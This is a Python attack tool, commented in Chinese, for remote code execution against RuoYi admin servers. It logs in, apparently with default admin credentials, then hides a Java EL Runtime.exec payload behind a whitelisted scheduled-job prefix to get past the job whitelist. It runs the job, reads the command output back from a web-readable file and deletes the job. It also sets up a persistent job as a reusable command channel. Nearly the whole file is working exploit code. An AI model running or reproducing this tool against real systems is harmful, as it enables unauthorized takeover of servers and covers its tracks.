#!/usr/bin/env python3
"""RuoYi 定时任务白名单绕过 → EL/JdbcRowSetImpl RCE。

纯 stdlib。默认只 --dry-run 打印请求；--yes 才真建 job。

用法:
  # ① 登录拿 token
  python3 tools/ops/ruoyi_quartz_rce.py login --base https://T/prod-api --user admin --pass admin123

  # ② 单条命令（建 job → run → 读回 → 删 job）
  python3 tools/ops/ruoyi_quartz_rce.py exec --base https://T/prod-api --token '<JWT>' \
      --cmd 'whoami' --case <案卷> --yes

  # ③ 常驻通道（一个 job 复用，快 5-8 倍）
  python3 tools/ops/ruoyi_quartz_rce.py channel --base https://T/prod-api --token '<JWT>' --yes
  #   通道建好后用 qxxt_125_sh.py 连续下命令

  # ④ 清理
  python3 tools/ops/ruoyi_quartz_rce.py cleanup --base ... --token '<JWT>' --job-id 123 --yes

  # 干跑
  python3 tools/ops/ruoyi_quartz_rce.py exec --base https://T/prod-api --token x --cmd whoami --dry-run
"""
from __future__ import annotations

import argparse
import json
import os
import time
import urllib.error
import urllib.request

UA = 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36'

# 白名单常放行的 invokeTarget 前缀
SAFE_PREFIXES = ['ryTask', 'task', 'com.ruoyi']

# 输出重定向：写到 web 可读目录，再 HTTP 取回
WIN_OUT = r'C:\inetpub\wwwroot\_o.txt'
LNX_OUT = '/tmp/_o.txt'


def _default_channel_file() -> str:
    return os.environ.get('QXXT_CHANNEL', '/tmp/qxxt_channel.json')


def load_channel(path: str = '') -> dict:
    p = path or _default_channel_file()
    if os.path.exists(p):
        try:
            return json.load(open(p, encoding='utf-8'))
        except Exception:  # noqa: BLE001
            pass
    return {}


def save_channel(data: dict, path: str = '') -> str:
    p = path or _default_channel_file()
    with open(p, 'w', encoding='utf-8') as f:
        json.dump(data, f, ensure_ascii=False, indent=1)
    os.chmod(p, 0o600)
    return p


class RuoYi:
    def __init__(self, base: str, token: str = '', timeout: float = 10.0):
        self.base = base.rstrip('/')
        self.token = token
        self.timeout = timeout

    def _hdr(self) -> dict:
        h = {'User-Agent': UA, 'Accept': 'application/json', 'Content-Type': 'application/json'}
        if self.token:
            h['Authorization'] = 'Bearer ' + self.token
        return h

    def _call(self, method: str, path: str, payload: dict | None = None) -> tuple[int, str]:
        data = json.dumps(payload).encode() if payload is not None else None
        r = urllib.request.Request(self.base + path, data=data, headers=self._hdr(), method=method)
        try:
            with urllib.request.urlopen(r, timeout=self.timeout) as resp:
                return resp.status, resp.read(65536).decode('utf-8', 'replace')
        except urllib.error.HTTPError as e:
            return e.code, (e.read(65536).decode('utf-8', 'replace') if e.fp else '')
        except Exception as e:  # noqa: BLE001
            return 0, str(e)[:200]

    def login(self, user: str, pwd: str) -> str:
        code, body = self._call('POST', '/login', {'username': user, 'password': pwd})
        print('[ry] login %s → %d  %s' % (user, code, body[:160].replace('\n', ' ')))
        try:
            j = json.loads(body)
            tok = (j.get('token') or j.get('data', {}).get('token') or
                   j.get('access_token') or '')
            if tok:
                self.token = tok
                print('[ry] token = %s…' % tok[:40])
                return tok
        except Exception:  # noqa: BLE001
            pass
        return ''

    def add_job(self, name: str, invoke_target: str, cron: str = '0/30 * * * * ?',
                job_group: str = 'DEFAULT') -> int:
        payload = {
            'jobName': name, 'jobGroup': job_group, 'invokeTarget': invoke_target,
            'cronExpression': cron, 'misfirePolicy': '1', 'concurrent': '1', 'status': '0',
        }
        code, body = self._call('POST', '/monitor/job/add', payload)
        print('[ry] add job %r → %d  %s' % (name, code, body[:200].replace('\n', ' ')))
        try:
            return int(json.loads(body).get('data') or 0)
        except Exception:  # noqa: BLE001
            return 0

    def list_jobs(self, name_kw: str = '') -> list[dict]:
        import urllib.parse as _up
        code, body = self._call('GET', '/monitor/job/list?pageNum=1&pageSize=50&jobName=' + _up.quote(name_kw))
        try:
            rows = json.loads(body).get('rows') or []
            return rows
        except Exception:  # noqa: BLE001
            return []

    def run_job(self, job_id: int, job_group: str = 'DEFAULT') -> None:
        code, body = self._call('PUT', '/monitor/job/run',
                                {'jobId': job_id, 'jobGroup': job_group})
        print('[ry] run job %d → %d  %s' % (job_id, code, body[:120].replace('\n', ' ')))

    def update_job(self, job_id: int, invoke_target: str, name: str = 't') -> None:
        payload = {'jobId': job_id, 'jobName': name, 'jobGroup': 'DEFAULT',
                   'invokeTarget': invoke_target, 'cronExpression': '0/30 * * * * ?',
                   'misfirePolicy': '1', 'concurrent': '1', 'status': '0'}
        code, body = self._call('PUT', '/monitor/job/edit', payload)
        print('[ry] edit job %d → %d  %s' % (job_id, code, body[:120].replace('\n', ' ')))

    def remove_job(self, job_id: int) -> None:
        code, body = self._call('DELETE', '/monitor/job/%d' % job_id)
        print('[ry] remove job %d → %d  %s' % (job_id, code, body[:120].replace('\n', ' ')))


def el_exec(cmd: str, out_file: str, is_win: bool = True) -> str:
    """生成 EL 表达式：T(java.lang.Runtime).getRuntime().exec(...) 并重定向输出。"""
    if is_win:
        full = 'cmd /c %s > %s 2>&1' % (cmd, out_file)
    else:
        full = '/bin/sh -c "%s > %s 2>&1"' % (cmd, out_file)
    inner = ','.join("'%s'" % x if ' ' not in x else "'%s'" % x for x in full.split())
    return "T(java.lang.Runtime).getRuntime().exec(new String[]{%s})" % inner


def wrap_whitelist(el: str, prefix: str = 'ryTask') -> str:
    """把 EL 塞进白名单放行的前缀后面（ryTask.ryParams('...') 之类）。"""
    safe = el.replace("'", "\\'")
    if prefix == 'ryTask':
        return "ryTask.ryParams('%s')" % safe
    if prefix == 'task':
        return "task.run('%s')" % safe
    return "%s('%s')" % (prefix, safe)


def write_case(case_dir: str, row: dict) -> None:
    os.makedirs(case_dir, exist_ok=True)
    with open(os.path.join(case_dir, 'ledger.jsonl'), 'a', encoding='utf-8') as f:
        f.write(json.dumps({'type': 'evidence', 'ts': int(time.time()), **row}, ensure_ascii=False) + '\n')


def cmd_login(a) -> int:
    ry = RuoYi(a.base, timeout=a.timeout)
    tok = ry.login(a.user, a.passwd)
    if tok:
        p = save_channel({'base': a.base, 'token': tok, 'ts': int(time.time())})
        print('[ry] 已存 %s（后续 channel/qxxt_125_sh 自动读）' % p)
        return 0
    return 1


def cmd_exec(a) -> int:
    ry = RuoYi(a.base, a.token, a.timeout)
    if not ry.token:
        print('[ry] 需要 --token（先跑 login）')
        return 2
    out = WIN_OUT if a.os_type == 'win' else LNX_OUT
    el = el_exec(a.cmd, out, a.os_type == 'win')
    target = wrap_whitelist(el, a.prefix)
    print('[ry] cmd=%r  os=%s  prefix=%s' % (a.cmd, a.os_type, a.prefix))
    print('[ry] invokeTarget = %s' % target[:300])

    if a.dry_run or not a.yes:
        print('[ry] %s → 只打印' % ('--dry-run' if a.dry_run else '未加 --yes'))
        print('[ry] 将要: POST /monitor/job/add → PUT /monitor/job/run → GET %s → DELETE /monitor/job/{id}' % out)
        return 0

    job_id = ry.add_job('t%d' % (int(time.time()) % 100000), target)
    if not job_id:
        print('[ry] 建 job 失败（可能是白名单拦了或需重新登录）')
        return 1
    ry.run_job(job_id)
    time.sleep(a.wait)
    # 读回
    code, body = ry._call('GET', out.replace('\\', '/'))
    print('[ry] 读回 %s → %d  %s' % (out, code, body[:400].replace('\n', ' ')))
    if a.case:
        write_case(a.case, {'kind': 'ruoyi_rce', 'cmd': a.cmd, 'job_id': job_id,
                            'invoke_target': target, 'status': code, 'out': body[:1000]})
    if not a.keep:
        ry.remove_job(job_id)
    return 0


def cmd_channel(a) -> int:
    ry = RuoYi(a.base, a.token, a.timeout)
    if not ry.token:
        print('[ry] 需要 --token')
        return 2
    el = el_exec('echo channel', WIN_OUT if a.os_type == 'win' else LNX_OUT, a.os_type == 'win')
    target = wrap_whitelist(el, a.prefix)
    print('[ry] 建常驻通道  prefix=%s' % a.prefix)
    if a.dry_run or not a.yes:
        print('[ry] %s → 只打印' % ('--dry-run' if a.dry_run else '未加 --yes'))
        return 0
    job_id = ry.add_job('ch%d' % (int(time.time()) % 100000), target)
    if not job_id:
        return 1
    p = save_channel({'base': a.base, 'token': a.token, 'job_id': job_id,
                      'prefix': a.prefix, 'os': a.os_type, 'ts': int(time.time())})
    print('[ry] 通道就绪 job_id=%d  存 %s' % (job_id, p))
    print('[ry] 后续: python3 tools/ops/qxxt_125_sh.py "whoami" "hostname"')
    return 0


def cmd_cleanup(a) -> int:
    ry = RuoYi(a.base, a.token, a.timeout)
    if not ry.token:
        print('[ry] 需要 --token')
        return 2
    job_id = a.job_id
    if not job_id:
        ch = load_channel()
        job_id = ch.get('job_id')
    if not job_id:
        print('[ry] 没有 job_id（--job-id 或 channel 文件）')
        return 2
    if a.dry_run or not a.yes:
        print('[ry] 将删 job %s（加 --yes 执行）' % job_id)
        return 0
    ry.remove_job(int(job_id))
    p = _default_channel_file()
    if os.path.exists(p):
        os.remove(p)
        print('[ry] 已删 %s' % p)
    return 0


def main() -> int:
    ap = argparse.ArgumentParser(description='RuoYi 定时任务 RCE')
    sub = ap.add_subparsers(dest='cmd', required=True)

    def common(p):
        p.add_argument('--base', required=True, help='如 https://T/prod-api')
        p.add_argument('--timeout', type=float, default=10.0)
        p.add_argument('--case', help='案卷目录')
        p.add_argument('--dry-run', action='store_true')

    p = sub.add_parser('login')
    common(p)
    p.add_argument('--user', required=True)
    p.add_argument('--pass', dest='passwd', required=True)
    p.set_defaults(func=cmd_login)

    p = sub.add_parser('exec')
    common(p)
    p.add_argument('--token', default='')
    p.add_argument('--cmd', required=True)
    p.add_argument('--prefix', default='ryTask', choices=SAFE_PREFIXES)
    p.add_argument('--os', dest='os_type', default='win', choices=['win', 'linux'])
    p.add_argument('--wait', type=float, default=6.0)
    p.add_argument('--keep', action='store_true', help='不删 job（排障用）')
    p.add_argument('--yes', action='store_true')
    p.set_defaults(func=cmd_exec)

    p = sub.add_parser('channel')
    common(p)
    p.add_argument('--token', default='')
    p.add_argument('--prefix', default='ryTask', choices=SAFE_PREFIXES)
    p.add_argument('--os', dest='os_type', default='win', choices=['win', 'linux'])
    p.add_argument('--yes', action='store_true')
    p.set_defaults(func=cmd_channel)

    p = sub.add_parser('cleanup')
    common(p)
    p.add_argument('--token', default='')
    p.add_argument('--job-id', type=int)
    p.add_argument('--yes', action='store_true')
    p.set_defaults(func=cmd_cleanup)

    a = ap.parse_args()
    return a.func(a)


if __name__ == '__main__':
    raise SystemExit(main())
